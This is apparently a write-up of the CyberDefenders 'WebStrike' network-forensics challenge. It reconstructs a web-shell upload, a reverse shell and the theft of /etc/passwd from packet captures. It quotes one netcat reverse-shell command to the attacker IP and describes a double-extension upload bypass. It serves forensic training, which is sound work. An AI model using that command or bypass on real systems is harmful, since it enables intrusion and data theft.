# WebStrike - Network Forensics Investigation

# Incident Summary
Challenge: WebStrike (CyberDefenders)  
Category: Network Forensics  
Difficulty: Easy  
Time to Complete: 45 minutes  
Status: Resolved 

# Executive Summary
A suspicious file was identified on a company web server raising alarms within the development team. Network traffic was captured and analyzed to determine the extent of compromise and unauthorized activity. This investigation successfully identified the attack origin, malicious file uploads, command and control communication, and data exfiltration.

# Timeline of Attack
 Date/Time | Event | Details 
|----------|-------|---------|
| N/A      | Reconnaissance | Attacker from Beijing (117.11.88.124) probes web server |
| N/A      | Initial Access | HTTP POST request to /reviews/upload.php |
| N/A      | Execution | Malicious web shell uploaded as image.jpeg.php |
| N/A      | Command & Control | Reverse shell establishes connection on port 8080 |
| N/A      | Exfiltration | passwd file stolen via curl command |

# Indicators of Compromise (IOCs)
# IP Addresses
Attacker IP: 117.11.88.124 (Beijing, China)
Victim Server IP: 24.49.63.79

# Files
Malicious Web Shell: image.jpeg.php
Upload Directory: /reviews/uploads/
Exfiltrated File: /etc/passwd

# Network
Attacker User Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0
C2 Port: 8080
C2 Command: nc 117.11.88.124 8080 (netcat reverse shell)

# Investigation Findings
Question 1: Geographic Origin
Answer: Beijing, China  
Method: IP geolocation lookup on 117.11.88.124

Question 2: Attacker User Agent
Answer: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0  
Method: HTTP packet analysis from POST requests

Question 3: Malicious Web Shell
Answer: image.jpeg.php  
Method: Analyzed POST request body in HTTP stream, identified double extension bypass technique

Question 4: Upload Directory
Answer: /reviews/uploads/  
Method: Filtered GET requests to locate where files were stored

Question 5: C2 Port
Answer: 8080  
Method: Analyzed TCP stream of uploaded web shell code, found netcat connection

Question 6: Exfiltrated Data
Answer: passwd  
Method: Followed TCP stream on port 8080, identified curl command exfiltrating /etc/passwd

# Attack Flow
Attacker (117.11.88.124)
POST /reviews/upload.php (Firefox on Linux)
Upload image.jpeg.php → /reviews/uploads/
Execute web shell → Establish reverse shell on port 8080
Exfiltrate /etc/passwd via curl to attacker's machine

# Tools & Techniques Used
Wireshark - PCAP analysis
TCP/HTTP Filtering - tcp.stream eq 4, http.request.method == POST

IP Geolocation - Threat intelligence lookup
Log Analysis - HTTP headers, POST request bodies, TCP streams
